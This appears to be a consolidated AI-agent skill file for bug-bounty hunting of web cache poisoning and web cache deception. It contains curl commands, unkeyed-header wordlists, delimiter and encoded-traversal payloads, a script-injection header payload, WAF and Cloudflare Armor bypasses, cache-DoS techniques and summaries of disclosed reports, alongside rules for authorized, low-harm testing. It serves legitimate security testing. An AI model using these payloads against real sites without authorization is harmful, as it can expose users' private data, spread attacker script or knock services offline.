---
name: cache-poison
description: Hunting skill for cache poison vulnerabilities. Built from 10 public bug bounty reports including X-Forwarded-Host poisoning, X-HTTP-Method-Override / GCS cache, reflected→stored XSS via cache, classic Omer-Gil Web Cache Deception, Cloudflare Cache Deception Armor bypass, session-token cache deception, Akamai hop-by-hop smuggling → server-side edge poisoning, and Kettle's 2024 path-normalization WCD against Cloudflare/Fastly/GCP. Use when hunting cache poisoning, Web Cache Deception, CDN-fronted apps.
---

# cache-poison — consolidated hunting skill

> **Consolidated skill.** Collected into one place from: `hunt-cache-poison`, `bug-bounty §Cache Poisoning / Web Cache Deception`.
> Original `hunt-*`/`*-hunter-agent` skills moved to `~/.claude/skills/.trash/`; the `bug-bounty`/`bb-local-toolkit`/`sec-88` mega-skills were mined but left intact.

# ═══ Part 1 — Deep hunting skill (from cache-poison) ═══

## Crown Jewel Targets

Cache poisoning is high-value because a single poisoned cache entry can affect thousands or millions of victims simultaneously — one request, mass exploitation. Payout scales with blast radius.

**Highest-value targets:**
- **CDN-served assets** (cdn.shopify.com, cloudfront distributions, Fastly/Akamai edges) — poisoning these affects every visitor globally
- **E-commerce platforms** with affiliate/referral flows (Shopify, WooCommerce storefronts) — session hijack or affiliate fraud potential
- **Gaming platforms with update servers** (rockstargames updates.* domains) — DoS on update delivery = widespread client breakage
- **Authentication endpoints** served through caches — leads to account takeover (the highest severity variant)
- **Asset CDNs** (JS/CSS delivery) — XSS payload delivery at scale
- **SaaS multi-tenant platforms** — one poisoned response bleeds into all tenants sharing a cache key

**Asset types that pay most:** CDN hostnames, subdomain-per-tenant patterns, update/download servers, login/account pages cached incorrectly, affiliate link shorteners.

---

## Attack Surface Signals

**URL patterns to look for:**
- `cdn.`, `assets.`, `static.`, `updates.`, `downloads.` subdomains
- URL path structures with extensions that look static: `/path/to/page.css`, `/account.php/nonexistent.jpg`
- Affiliate/link shortener endpoints: `/link/`, `/go/`, `/ref/`, `/out/`
- Paths that mix dynamic content with cacheable-looking URLs

**Response headers that signal a cache:**
```
X-Cache: HIT / MISS
X-Cache-Status: HIT
CF-Cache-Status: HIT / MISS (Cloudflare)
Age: <nonzero>
Via: 1.1 varnish / cloudfront / fastly
Cache-Control: public, max-age=...
Surrogate-Control: max-age=...
X-Served-By: cache-...
```

**JS/tech stack signals:**
- Fastly, Varnish, Cloudfront, Akamai, Nginx proxy_cache in response headers
- Shopify/Linkpop stacks with third-party integrations
- Platforms using path-based routing without normalizing trailing segments
- Servers that reflect unvalidated headers into responses (Host, X-Forwarded-Host, X-Original-URL)

**Dangerous header candidates (unkeyed inputs):**
```
X-Forwarded-Host
X-Host
X-Forwarded-Scheme
X-Original-URL
X-Rewrite-URL
Forwarded
X-HTTP-Method-Override
```

---

## Step-by-Step Hunting Methodology

1. **Map cache infrastructure.** Send a GET to the target and inspect response headers. Identify the caching layer (Cloudflare, Fastly, Varnish, Nginx). Note `Age`, `X-Cache`, `CF-Cache-Status` headers.

2. **Identify cache key components.** Send two identical requests — if `Age` increments, the response is cached. Vary headers one-by-one (e.g., add `X-Forwarded-Host`) to determine which headers are NOT included in the cache key (unkeyed).

3. **Test unkeyed header reflection.** Add `X-Forwarded-Host: evil.com` and check if the value appears in the response body (redirects, canonical links, CSP headers, JS src attributes, meta tags). Do this on a cache MISS to avoid poisoning yourself first.

4. **Test URL path manipulation (Web Cache Deception).** Append fake static extensions to dynamic endpoints:
   - `GET /account/profile.css`
   - `GET /dashboard/settings.jpg`
   - `GET /affiliate-link/target.js`
   Check if the server returns dynamic content AND the cache stores it.

5. **Test for DoS via cache poisoning.** Send a request with a header that causes a 4xx/5xx error and check if that error response gets cached:
   - Malformed `Host` header
   - `X-Forwarded-Host` pointing to an invalid host
   - Oversized headers that trigger backend errors

6. **Confirm unkeyed parameter poisoning.** Try query parameter fatigue or HTTP parameter pollution:
   - `GET /page?utm_source="><script>alert(1)</script>`
   Check if the param is reflected and cached for clean requests to `/page`.

7. **Validate cache storage.** After sending a potentially poisoned request, immediately request the same URL WITHOUT the malicious header from a different IP or incognito session. If you receive the poisoned response — it's confirmed.

8. **Measure cache TTL.** Check `Cache-Control: max-age` and `Age` to understand how long the poison persists and whether it's exploitable before expiry.

9. **Check affiliate/link flows specifically.** For platforms like Linkpop, test whether the referrer/product URL is embedded in a cacheable response that another user will receive.

10. **Document blast radius.** Determine: global CDN edge (worldwide), regional cache, or single-server cache. This directly affects severity rating.

---

## Payload & Detection Patterns

**Confirm caching behavior:**
```bash
# Send twice, compare Age header
curl -s -I "https://target.com/page" | grep -i "age\|x-cache\|cf-cache"
curl -s -I "https://target.com/page" | grep -i "age\|x-cache\|cf-cache"
```

**Test unkeyed X-Forwarded-Host:**
```bash
curl -s -H "X-Forwarded-Host: evil.attacker.com" \
  "https://target.com/page" | grep -i "evil.attacker.com"
```

**Test Web Cache Deception (path appending):**
```bash
# Authenticated session cookie required
curl -s -b "session=YOUR_SESSION" \
  "https://target.com/account/profile.css"

# Then fetch without auth from another client
curl -s "https://target.com/account/profile.css"
```

**Force cache miss to test poison without hitting cached version:**
```bash
curl -s -H "Cache-Control: no-cache" \
     -H "X-Forwarded-Host: canary.attacker.com" \
     "https://target.com/page"
```

**DoS via poisoned error response:**
```bash
curl -s -H "X-Forwarded-Host: aaaaaaaaaaa.invalid" \
  "https://target.com/js/app.js" -I
# Check if next clean request returns error
curl -s -I "https://target.com/js/app.js" | grep "HTTP/"
```

**Grep patterns in Burp/ZAP response history:**
```
# Headers indicating cache hit
X-Cache: HIT
CF-Cache-Status: HIT
Age: [1-9]

# Reflected unkeyed input in body
evil\.attacker\.com
canary\d+\.

# Web cache deception indicators
Content-Type: text/css  (but response is HTML/JSON)
Cache-Control: public.*max-age  (on authenticated endpoint)
```

**Parameter pollution test:**
```bash
curl -s "https://target.com/page?cb=1&param=CANARY_VALUE" | grep CANARY_VALUE
# Then check if clean request returns poisoned version
curl -s "https://target.com/page?cb=1"
```

**Burp Suite Intruder wordlist for unkeyed headers:**
```
X-Forwarded-Host
X-Host
X-Forwarded-Server
X-HTTP-Host-Override
Forwarded
X-Original-URL
X-Rewrite-URL
X-Forwarded-Scheme
X-Forwarded-Proto
True-Client-IP
```

---

## Operator Field Methodology — WCD/WCP (Amr Alaa session notes)

Distilled from an operator session, corrected against PortSwigger WCD/WCP labs, Doyhenard's "Gotta cache 'em all" (Black Hat/DEF CON 32 2024), and disclosed reports (ChatGPT ATO, 404-PII cases, H1 #1391635). Folds in the two-class split, delimiter/normalization fuzzing, cached-404 PII hunting, and Param-Miner discipline. Read this AFTER "Step-by-Step Hunting Methodology" — it sharpens the *deception* half and the *unkeyed-input* half rather than repeating the unkeyed-header walk above.

### WCD vs WCP — pick the right class before you touch the cache

| | **WCD (Deception)** | **WCP (Poisoning)** |
|---|---|---|
| Direction | Inbound — attacker **reads ONE victim's** private response | Outbound — attacker **injects content served to MANY** victims |
| Goal | Extract sensitive data: session/CSRF tokens, API keys, PII, order history | Inject malicious content: stored XSS, open-redirect, DoS error page |
| Root cause | Cache vs origin **parse the URL path differently** (delimiter/normalization/extension) | Back-end reflects an **unkeyed input** that the cache ignores in its key |
| Attacker controls | The URL the victim is lured to; then re-requests it himself | An unkeyed header/param on a request to a victim-shared URL |
| Proof | A cookieless 2nd client retrieves the victim's data with cache **HIT** | A clean request **without** the injected input still returns the payload + **HIT** |

Do not conflate them in one report — different root causes, different proof standards, different severity math. Mislabeling burns triager trust. (The X-Forwarded-Host / X-HTTP-Method-Override / hop-by-hop cases already in this skill are **WCP**, not WCD.)

### WCD field workflow — delimiter & normalization discrimination

1. **Find an identity-reflecting endpoint via Burp grep.** Some sensitive data never renders visibly — search raw **responses (headers + body)** in proxy history for your own account's markers: registered email, full name, CSRF/session token, API key, purchase IDs. Every endpoint that echoes your identity is a WCD candidate.
2. **Fingerprint the origin stack first.** Delimiters are framework-specific — firing the wrong one yields no discrepancy: `;` = Java/Spring matrix vars + Tomcat path params · `.` = Rails format specifier · `%00` = OpenLiteSpeed · `%0a` = Nginx-with-rewrite · `%5c` = IIS backslash.
3. **Identify the cache RULE, not just "is it cached".** Three rule types dictate the attack: **extension** (`.css`/`.js`/`.png`… → append a fake suffix) · **static-directory/prefix** (`/static` `/assets` `/resources` `/media` → traverse into the prefix) · **exact-file** (`robots.txt` `favicon.ico` `index.html` → normalize onto it). Cloudflare caches `robots.txt`/`favicon.ico` and ~15 static extensions by default.
4. **Get the normalization DIRECTION right** (swapping these fails silently):
   - **Origin normalizes, cache does not** (Cloudflare / GCP / Fastly — they do NOT normalize before cache-rule eval): put the traversal AFTER the static prefix → `/resources/..%2fmy-account`. Cache keys on `/resources`, origin resolves to `/my-account`.
   - **Cache normalizes, origin does not** (CloudFront / Azure / Imperva — they DO normalize before rules): you MUST add an origin **delimiter** to truncate, then traverse toward the static dir → `/my-account%23%2f%2e%2e%2fresources`. Origin truncates at `%23`(#), cache resolves `..` to `/resources`.
5. **Confirm the origin actually serves the authed body** for the crafted path. If `/my-account/wcd.css` 404s or 302s at origin, there is no deception — the `.css` extension alone proves nothing.
6. **Validate cross-client.** Prime with the (operator-controlled victim B) authed cookie, then re-fetch the **same crafted URL cookieless** from a separate client/IP. A 200 with B's data + `CF-Cache-Status: HIT` / nonzero growing `Age` = confirmed. Same-session "leak" = self-cache = N/A.

`Cache-Control: no-store` on the dynamic page does **NOT** mean safe — extension/directory cache rules routinely ignore origin caching headers. Test the static-suffix variant directly. A non-cached bare 404 also does not rule out a static-directory rule (404s are sometimes simply not cached).

### Payloads — delimiter / traversal set

```
# Encode the ENTIRE dot-segment — NEVER send literal ../ (the victim's BROWSER
# collapses it before the request is sent, killing the discrepancy).

# Extension-rule WCD (origin ignores trailing segment, REST routing) — lab-verified
GET /my-account/wcd.js
GET /api/orders/123/foo.css

# Path delimiter — origin truncates, cache keeps the .ext (fingerprint the stack)
GET /my-account;wcd.js          # ; Spring/Tomcat
GET /api/account%00wcd.css      # %00 OpenLiteSpeed
GET /users/account%0awcd.js     # %0a Nginx-rewrite
GET /account.foo.css            # . Rails

# Encoded-delimiter DECODING discrepancy — origin decodes %23-># & truncates
GET /profile%23wcd.css

# (A) ORIGIN normalizes, cache does not  -> Cloudflare/GCP/Fastly  (lab-verified)
GET /resources/..%2fmy-account
GET /static/..%2faccount
GET /assets/%2e%2e%2fprofile

# (B) CACHE normalizes, origin does not  -> CloudFront/Azure/Imperva  (lab-verified)
GET /my-account%23%2f%2e%2e%2fresources?wcd
GET /my-account%3f%2f%2e%2e%2fresources

# Exact-file rule via normalization, and IIS backslash variant
GET /profile%2f%2e%2e%2findex.html
GET /static/..%5caccount

# Full delimiter enumeration set — append a static .css/.js after each, raw AND %-encoded
! " # $ % & ' ( ) * + , - . / : ; < = > ? @ [ \ ] ^ _ ` { | } ~
```

> Cloudflare **Cache Deception Armor** validates extension-vs-Content-Type, so a naive `/page.css` on an HTML body won't cache. Directory-prefix and delimiter variants (which produce a genuinely static-looking key) bypass it. The historic `.avif` allowlist gap (H1 #1391635) is **FIXED** — do not claim it works today; re-test current Armor with a normalization/delimiter discrepancy, not a raw extension append.

### Cached-404 PII (high-yield, often-missed)

Sites commonly add `no-store`/`private` to API and session endpoints but forget the dedicated `/404` / catch-all error page. If that error page reflects victim-derived data (email, name, requested path, an unkeyed `X-Forwarded-*`) and is cacheable, it is a clean WCD disclosure.

```bash
# 1. Does the 404 reflect my input AND set a cacheable header?
curl -s -i 'https://target/nonexistent-aaaa?probe=CANARY12345' \
  | grep -iE 'cache-control|cf-cache-status|age|x-cache|content-type'
#   Want: CANARY12345 reflected in body + Cache-Control: public (or no-store ABSENT)

# 2. Prime authed (operator victim B), then fetch cookieless within TTL
#    (Cloudflare default 404 TTL ~ 3 min · Akamai ~ 10 s · GCP negative-cache OFF by default)
curl -s -i -b 'session=B_COOKIE' 'https://target/favicon.ico?wcd=13337'   # prime
curl -s -i                       'https://target/favicon.ico?wcd=13337'   # anon -> expect HIT + B's PII
```

`CF-Cache-Status: DYNAMIC` = deliberately NOT cached (secure state) — not a hit. Real hit = `HIT` **plus** an `Age` header. A cached 404 alone is RFC-permitted and benign; severity anchors on the **reflected victim data**, never on the HIT.

### WCP field workflow — Param Miner + the cache-buster safety rule

1. **Discover unkeyed inputs with Param Miner** (Burp BApp): right-click → Extensions → Param Miner → *Guess headers* / *Guess cookies* / *Guess GET parameters*. It diffs responses to find inputs that change output but are absent from the cache key. Keep **"Add fcbz cachebuster"** / *Add static cachebuster* ENABLED so its probes never poison the shared cache.
2. **An unkeyed input that changes the response is a LEAD, not a finding.** Confirm (a) the response is actually cacheable — drive `MISS -> HIT` — and (b) the value reaches a dangerous sink (XSS, redirect, `<script src>` import).
3. **Escalate Self-XSS → Stored-XSS-via-cache.** An unkeyed header reflected unescaped (canonically `X-Forwarded-Host`) converts an attacker-only reflected XSS into one cached and served to **every** edge visitor of that URL — no per-victim interaction:
   ```
   X-Forwarded-Host: a."><script>alert(document.domain)</script>
   ```
4. **Prove on the SHARED key.** Send the poisoning request once with the unkeyed header, then send a **clean** request **without** it to the same URL — payload still present + `HIT` = confirmed. Re-sending *with* the header only proves reflection.
5. **Escalate impact honestly:** Low/Med (name/locale, poisoned redirect, cache-DoS) → High (PII / CSRF token / API key cached) → Critical (live **session/auth token** leak → demonstrated ATO, or attacker-JS cached and served to others). A CSRF-token leak is **High on its own** — only Critical if you prove the full state-changing chain end-to-end.

> **Cache-buster safety rule (non-negotiable):** during DISCOVERY, append a **unique** value to a **keyed** input (normally the query string, e.g. `?cb=8f3a1d2e`) on every probe so each test lands in its OWN cache entry and is never served to real users. First confirm the buster actually produces a fresh `MISS` — if the cache keys on path only / normalizes the param, `?cb=` does NOT isolate you and you risk poisoning everyone. Only let a victim-shared key receive your payload to prove impact, and then only with a **benign** marker (`alert`/console), on operator test accounts, on a short-TTL/unindexed path — **never poison the real shared entry that other users receive.**

### Operator heuristics & gotchas

- **~90% of authenticated, per-user CDN-fronted stores carry a WCD-class bug** — UNVERIFIED operator heuristic, not a measured rate. The sourced claim (USENIX "Cached and Confused", 2020) is only qualitative: WCD is widespread on authenticated/personalized CDN-fronted pages and persists long after disclosure. Use it to prioritize targets, never to assert a finding.
- **Don't trust the scanner.** The PortSwigger WCD Burp extension and generic scanners test a fixed extension list and miss delimiter/normalization variants (`;` `%00` `%0a` encoded dot-segments). Manual delimiter fuzzing is mandatory — false negatives are the default here.
- **Case-folding / double-encoding (`.Css`, `%252e`) are NOT general bypasses** — they only work where a specific decode/case discrepancy exists between two hops. Enumerate them as per-target test cases (low confidence), not as facts.
- `#` is the only delimiter normally reachable through a victim's **browser** click — browsers strip the fragment before sending. Other delimiters (`;`, `%2f`, `%2e%2e`) require the victim to follow a fully pre-encoded URL or out-of-band delivery; weigh that in exploitability.

---

## Common Root Causes

1. **CDN misconfiguration — caching based on URL path only.** Engineers configure cache rules like "cache everything matching `*.js`" without realizing the path can be appended to dynamic routes. The origin server ignores the extra path segments, but the CDN uses them as cache keys.

2. **Unkeyed header forwarding.** Developers configure reverse proxies to forward `X-Forwarded-Host` to backends for URL generation (canonical links, redirects, password reset emails) without including it in the cache key. The CDN caches the poisoned response.

3. **Web Cache Deception via permissive routing.** Frameworks that normalize URLs (e.g., Rails, Express) accept `/account/settings.css` and serve the same response as `/account/settings`. The CDN sees a `.css` extension and applies aggressive caching rules.

4. **Shared caching of multi-tenant responses.** SaaS platforms that use a single CDN without tenant isolation in the cache key allow cross-tenant cache poisoning.

5. **Error responses cached without thought.** Backend errors (404, 500) triggered by attacker-controlled input get cached, causing DoS for legitimate users. Developers implement caching without excluding error status codes.

6. **Lazy `Vary` header implementation.** Developers know they should add `Vary: X-Forwarded-Host` but forget, or CDNs strip/ignore `Vary` headers entirely (Cloudflare historically strips Vary on some asset types).

7. **Third-party integrations with URL reflection.** Affiliate/link tracking systems (like Shopify Linkpop) reflect the destination URL in metadata, canonical tags, or redirects — and these get cached globally.

---

## Bypass Techniques

**Defense: WAF blocking known poison headers**
- Bypass: Use less-common header variants: `X-Host`, `X-Forwarded-Server`, `X-HTTP-Host-Override`, `Forwarded: host=evil.com`, `X-Original-URL`
- Bypass: Header value encoding: `X-Forwarded-Host: evil%2ecom`
- Bypass: Case variation: `x-forwarded-host`, `X-FORWARDED-HOST`

**Defense: Stripping attacker-supplied headers at edge**
- Bypass: Use HTTP/2 pseudo-header manipulation if the proxy downgrades to HTTP/1.1
- Bypass: Inject via HTTP Request Smuggling — smuggle a request with poison headers past the WAF to hit the cache server directly

**Defense: Require authentication before caching**
- Bypass: Web Cache Deception — trick the cache into storing authenticated content by appending `.css`/`.js` to the URL, which matches a cache rule that ignores auth

**Defense: Cache key includes full URL with query string**
- Bypass: HTTP Parameter Pollution — some parsers take the first occurrence, caches key on full string; inject `?legit=1&param=evil` and cache stores it under `?legit=1&param=evil` but victim visits `?legit=1`
- Bypass: Fat GET request — send body parameters that the backend processes but the cache ignores

**Defense: Short TTL / rapid cache purging**
- Bypass: Automate re-poisoning; send the poison request in a loop just ahead of TTL expiry
- Bypass: Target CDN nodes with longer default TTLs by routing requests through specific PoPs

**Defense: `Cache-Control: private` on sensitive endpoints**
- Bypass: Check if CDN respects this header (some CDNs ignore it if an admin has overridden cache rules globally)
- Bypass: Find adjacent cacheable endpoints that reflect the same sensitive data

---

## Gate 0 Validation

1. **What can the attacker DO right now?**
   The attacker must be able to poison a cache entry and then demonstrate that a *separate, unauthenticated request* from a different client/IP receives the poisoned response — not just their own browser. If only the attacker sees the effect, it's not cache poisoning.

2. **What does the victim LOSE?**
   Must be one of: (a) session/account compromise via reflected credentials in poisoned response, (b) execution of attacker-controlled JS via poisoned asset, (c) service denial where legitimate requests return error responses, or (d) sensitive data disclosure (account details cached and served to other users). "Weird response headers" alone is not impact.

3. **Can it be reproduced in 10 minutes from scratch?**
   You must be able to: send the poisoning request → wait for cache store → fetch the URL from incognito/different IP → observe poisoned response. If you can't demonstrate this clean reproduction with a second client, the cache may not actually be storing the poison and the report isn't ready.

---

## Real Impact Examples

**Scenario 1 — Mass DoS on CDN Asset Delivery (Shopify CDN)**
An attacker identified that CDN-served JavaScript assets on `cdn.shopify.com` could be poisoned by sending a request with a crafted header that caused the origin to return a 4xx error. The CDN cached this error response. Any merchant storefront loading that asset then received the cached error instead of the valid JS file — breaking checkout flows and storefront functionality across all stores sharing that CDN path. One HTTP request, global merchant impact, persisting until cache TTL expired.

**Scenario 2 — Account Takeover via Web Cache Deception**
On a platform serving authenticated account pages, an attacker crafted a URL like `/account/profile/photo.jpg` and sent it to a victim (via phishing link). When the victim (authenticated) visited the URL, the server responded with their full account profile page (name, email, session tokens). Because the URL ended in `.jpg`, the CDN cached the authenticated response publicly. The attacker then fetched `/account/profile/photo.jpg` without authentication and received the victim's account data — enabling full account takeover. Impact was amplified because the cache served the same response to any subsequent requester.

**Scenario 3 — Affiliate Link Hijacking via URL Path Manipulation (Shopify Linkpop)**
An attacker discovered that the Linkpop affiliate link service would cache responses based on URL path but reflected a manipulated product destination URL in the cached HTML. By visiting a specially crafted path before legitimate users, the attacker poisoned the cache to redirect affiliate clicks to an attacker-controlled domain instead of the legitimate Amazon product. Victims clicking what appeared to be valid merchant links were sent to attacker infrastructure, enabling credential phishing and loss of affiliate commission revenue for the legitimate merchant.

---

## Disclosed Report Citations (Backfill +6 — 2017-2024)

The following real, verified bug-bounty / coordinated-disclosure cases extend this skill. Spans the two major families: cache **poisoning** (attacker influences a cached response served to victims) and cache **deception** (attacker tricks the cache into storing a victim's private response).

5. **Shopify — Cache poisoning via X-Forwarded-Host** ([H1 #977851](https://hackerone.com/reports/977851))
    - Subclass: X-Forwarded-Host header poisoning (unkeyed input → redirect/script-src corruption)
    - Payload: `GET /any-path` with `X-Forwarded-Host: attacker.com` — single request persisted attacker host in cached response across `apps.shopify.com` and localized subdomains
    - Root cause: X-Forwarded-Host influenced asset/redirect URL generation but was NOT part of the cache key
    - Year: 2020 — **$1,300 → escalated to $6,300** (one-shot poison, multi-host blast radius)

6. **HackerOne — Cache poisoning DoS via X-Forwarded-Port** ([H1 #409370](https://hackerone.com/reports/409370))
    - Subclass: X-Forwarded-Host / X-Forwarded-Port DoS (poisoned redirect to invalid port)
    - Payload: `GET /<redirect-path>` with `X-Forwarded-Port: 1` — cached 301 redirect pointed legitimate users at port 1, breaking access
    - Root cause: trusted X-Forwarded-* headers in 301 redirect generation; cache stored the bad Location
    - Year: 2018 — **$2,500** (foundational H1-on-H1 case)

7. **GitLab — Cache poisoning DoS via X-HTTP-Method-Override** ([H1 #1160407](https://hackerone.com/reports/1160407))
    - Subclass: method-cloaking / GCS cache-key bleed (HEAD response stored under GET key)
    - Payload: `GET /assets/webpack/*.js` with `X-HTTP-Method-Override: HEAD` — GCS backend honored the override and returned an empty body; CDN cached it as the canonical GET response
    - Root cause: CDN cache not method-aware; HEAD body (empty) overwrote GET entry for cached static assets
    - Year: 2021 — **$2,500** (DoS normally OOS, paid for novelty)

8. **PayPal — Web Cache Deception (Omer Gil original)** ([Blog](https://omergil.blogspot.com/2017/02/web-cache-deception-attack.html))
    - Subclass: classic WCD via `.css`/`.jpg`/etc. path appending on authenticated routes
    - Payload: `GET https://www.paypal.com/myaccount/home/foo.css` — origin served full authenticated account page; CDN cached it as "static .css" for ~5 hours
    - Root cause: origin routed unknown path suffixes to the parent dynamic handler; CDN cached based purely on the static-looking file extension
    - Year: 2017 — **$3,000** (PortSwigger Top-10 Web Hacking Technique of 2017, #2)

9. **Cloudflare PBB — Cache Deception Armor bypass via `.avif`** ([H1 #1391635](https://hackerone.com/reports/1391635))
    - Subclass: CDN-specific allowlist bypass (Cloudflare's WCD protection feature) using an obscure image extension
    - Payload: `GET https://<protected-origin>/account/me.avif` — Cloudflare's Cache Deception Armor extension list omitted `.avif`, so the authenticated HTML response was cached
    - Root cause: Cache Deception Armor used a static, incomplete extension allowlist that did not cover modern image MIME types
    - Year: 2022 — Cloudflare PBB bounty (amount undisclosed)

10. **Akamai (PayPal/Airbnb/Goldman Sachs) — Hop-by-hop header smuggling → server-side edge poisoning** ([Tediosi & Mariani writeup](https://medium.com/@jacopotediosi/worldwide-server-side-cache-poisoning-on-all-akamai-edge-nodes-50k-bounty-earned-f97d80f3922b))
    - Subclass: CDN-specific request-smuggling that lands attacker responses in Akamai's edge cache for nearby IPs
    - Payload: `Connection: Content-Length` + crafted request — Akamai's first proxy stripped Content-Length as hop-by-hop, second proxy treated body as a second request whose response was cached at the edge
    - Root cause: inconsistent handling of hop-by-hop headers across Akamai proxy tiers caused desync; smuggled responses were server-side cached globally
    - Year: 2022 — **>$50K total** across affected programs (PayPal $25,200 + Airbnb $14,875 + Goldman Sachs $100), PortSwigger Top-10 Web Hacking Techniques 2022 nominee

---

## Related Skills & Chains

- **`xss`** — Cache poisoning is the multiplier that turns reflected XSS (low-severity self-inflicted) into stored XSS across every CDN-edge visitor. Chain primitive: `X-Forwarded-Host: attacker.com` poisons cached script src → cached response now contains `<script src="//attacker.com/x.js">` → every visitor to that CDN edge executes attacker JS, persistent for the full Cache-Control max-age.
- **`http-smuggling`** — Smuggling bypasses front-end cache-key normalization and WAF stripping of poison headers, hitting the cache server directly. Chain primitive: CL.TE smuggle delivers `X-Forwarded-Host: attacker.com` to the cache backend past the WAF that stripped it at the edge → poisoned entry stored under the victim's normal URL → de-sync poisoning where the smuggled request becomes the cached response for the next victim.
- **`auth-bypass`** — Web Cache Deception turns authenticated pages into publicly-cached responses, leaking session-bound content to unauthenticated attackers. Chain primitive: `/account/profile.css` served as authenticated HTML, cached as static asset → attacker fetches same URL without auth and reads victim's email/tokens → session cookies in body → full ATO.
- **`security-arsenal`** — Reach for the unkeyed-header wordlist (`X-Forwarded-Host`, `X-Host`, `X-Forwarded-Server`, `X-HTTP-Host-Override`, `Forwarded`, `X-Original-URL`) and the WCD path-extension + delimiter/normalization list (`.css`, `.js`, `.jpg`, `.ico`, `;wcd.css`, `%00wcd.js`, `/resources/..%2f<dyn>`, `<dyn>%23%2f%2e%2e%2f<staticdir>`) before hand-fuzzing.
- **`triage-validation`** — Run the Pre-Severity Gate before claiming Critical: the poisoned response MUST be reproducible from a separate IP/incognito without your poison headers. If only your own browser sees the effect, it's a self-cache and N/A.

---

# ═══ Part 2 — Field notes (from bug-bounty) ═══

## Cache Poisoning / Web Cache Deception
- [ ] Test `X-Forwarded-Host`, `X-Original-URL`, `X-Rewrite-URL` -- unkeyed headers reflected in response
- [ ] Parameter cloaking (`?param=value;poison=xss`)
- [ ] Fat GET (body params on GET requests)
- [ ] Web cache deception (`/account/settings.css` -- trick cache into storing private response)
- [ ] Param Miner (Burp extension) -- auto-discovers unkeyed headers

---

## Related sec-88 references (left in place, not dismantled)

- `~/.claude/skills/sec-88/references/web-modern-session-defense.md`


# ═══ Technique cards (folded from methodology/cards/vuln) ═══

**Navigation — folded technique cards.** The three cards below extend this skill's cache-poisoning/Web-Cache-Deception core with compact, fingerprint-first HackTricks distillations: a dual-class primer, a URL/parse-discrepancy playbook, and a dedicated denial-of-service taxonomy. Scan this map first, then jump to the anchor.

**Grouped index**

- **Both-class primer (poison + deceive)**
  - *Cache Poisoning and Cache Deception* (`cache-deception.md`) — the full taxonomy: unkeyed-header poisoning, static-extension/CSPT deception, cookie reflection, Sitecore HtmlCache, with a broad payload and tooling bank.
- **Parse / normalization discrepancy**
  - *Cache poisoning via cache/origin URL discrepancies* (`cache-poisoning-via-url-discrepancies.md`) — framework delimiter + encoded-dot-segment + static-dir tricks (Kettle "Gotta cache 'em all") to store a dynamic response under a cacheable key.
- **Denial of service**
  - *Cache Poisoning to DoS / CPDoS* (`cache-poisoning-to-dos.md`) — HHO/HMC/HMO, unkeyed-port, long-redirect, and framework-cache (Next.js ISR) poisoning that blanks or errors a shared object.

**Overlap & dedup (nothing is deleted — this only guides reading)**

- `cache-deception.md` substantially repeats *Part 1 → "Operator Field Methodology — WCD/WCP"*. Treat **Part 1 as primary** (lab-verified, normalization-direction detail); use the card as a supplementary payload/tooling quick-reference.
- `cache-poisoning-via-url-discrepancies.md` overlaps *Part 1 → "WCD field workflow — delimiter & normalization discrimination"*. Same primary/supplementary split.
- `cache-poisoning-to-dos.md` is **broader than the skill's original DoS notes** (which are scattered across Step 5 and the X-Forwarded-Port / X-HTTP-Method-Override citations) — treat this **card as primary for DoS**, the original mentions as cross-reference.

*Flag:* the task brief listed `regular-expression-denial-of-service-redos.md` as folded here — it is absent from this file (the DoS card present is CPDoS) and would be off-class for cache-poison regardless.

## Cross-references (full text lives in the sibling skill)

- `abusing-hop-by-hop-headers.md` — primary home: `special-http-headers` skill
- `browser-http-request-smuggling.md` — primary home: `http-smuggling` skill
- `chrome-cache-to-xss.md` — primary home: `xss` skill
- `client-side-path-traversal.md` — primary home: `client-side-path-traversal` skill
- `cors-bypass.md` — primary home: `cors` skill
- `crlf-0d-0a.md` — primary home: `crlf` skill
- `http-request-smuggling.md` — primary home: `http-smuggling` skill
- `http-response-smuggling-desync.md` — primary home: `http-smuggling` skill
- `request-smuggling-in-http-2-downgrades.md` — primary home: `http-smuggling` skill
- `server-side-inclusion-edge-side-inclusion-injection.md` — primary home: `ssi-esi-injection` skill
- `special-http-headers.md` — primary home: `special-http-headers` skill

## Cards

<!-- card:cache-deception.md -->
### ▸ Cache Poisoning and Cache Deception
*source: `methodology/cards/vuln/cache-deception.md`*

# Cache Poisoning and Cache Deception

`pentesting-web/cache-deception/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/cache-deception/README.md)

> Manipulating shared caches to either serve attacker-controlled content to all users (poisoning) or capture another user's sensitive response (deception), via unkeyed inputs, URL/normalization discrepancies, extension confusion, and CSPT chains.

## Fire when you see (fingerprints)
- Cache status headers: X-Cache: miss/hit, CF-Cache-Status, Age, Cache-Control (public/max-age vs private/no-store), Vary
- Response reflects request headers: X-Forwarded-Host, X-Forwarded-For, X-Forwarded-Scheme, X-Host in body/redirects/OG tags/script src
- Static-extension caching: .css/.js/.png/.avif paths cached regardless of content-type
- Authenticated HTML page returning X-Cache: MISS then HIT on replay; per-user secrets (JWT/CSRF/email) embedded in HTML/inline JS
- SPA concatenating user-controlled path segment into API URL while attaching auth header (CSPT)
- CDN that caches path /share/* without normalizing %2F..%2F


## Detection
- Discover unkeyed inputs with Param Miner (brute-force params/headers that change response but are not in cache key)
- Send bad/illegal header -> 400, then normal request; if 400 served from cache it is cacheable error (DoS/poison signal)
- Inspect X-Cache/Age/Cache-Control/Vary; test with different browsers and User-Agents
- Cache deception: request profile.php/nonexistent.js, /.js, /.css, /test.js, /../test.js, /%2e%2e/test.js, lesser-known .avif; check sensitive body returned + cached
- Authenticated HTML WCD: authenticate, replay exact request in Repeater, compare X-Cache/Age/Cache-Control, inspect cached body for secrets; add attacker ?cacheBuster=1 to isolate key
- Compression mismatch: compare authenticated endpoint cache headers with and without Accept-Encoding: gzip (RubyGems Rack::Deflater before Rack::ETag losing private)
- CSPT WCD: find client code concatenating user input into API path + auth header; inject ../ to retarget to cacheable .css variant


## Exploitation
- Classic poisoning: reflect X-Forwarded-Host/X-Forwarded-For unsanitized into script src or redirect, get cached, served to all
- JS asset redirect->stored XSS: X-Forwarded-Host makes /assets/main.js a 301 to attacker JS across subdomains
- Open Graph meta poisoning via X-Forwarded-Host -> stored XSS distributed by social scrapers
- Method-override DoS: X-HTTP-Method-Override: HEAD on static asset -> cacheable 200 Content-Length:0 empties bundle
- Scheme spoof: X-Forwarded-Scheme: http on static asset -> cacheable 301 redirect loop (DoS)
- Fat GET: param in URL (keyed) and body (used by backend) diverge
- Parameter cloaking: ; separator (Ruby) hides unkeyed params inside keyed ones
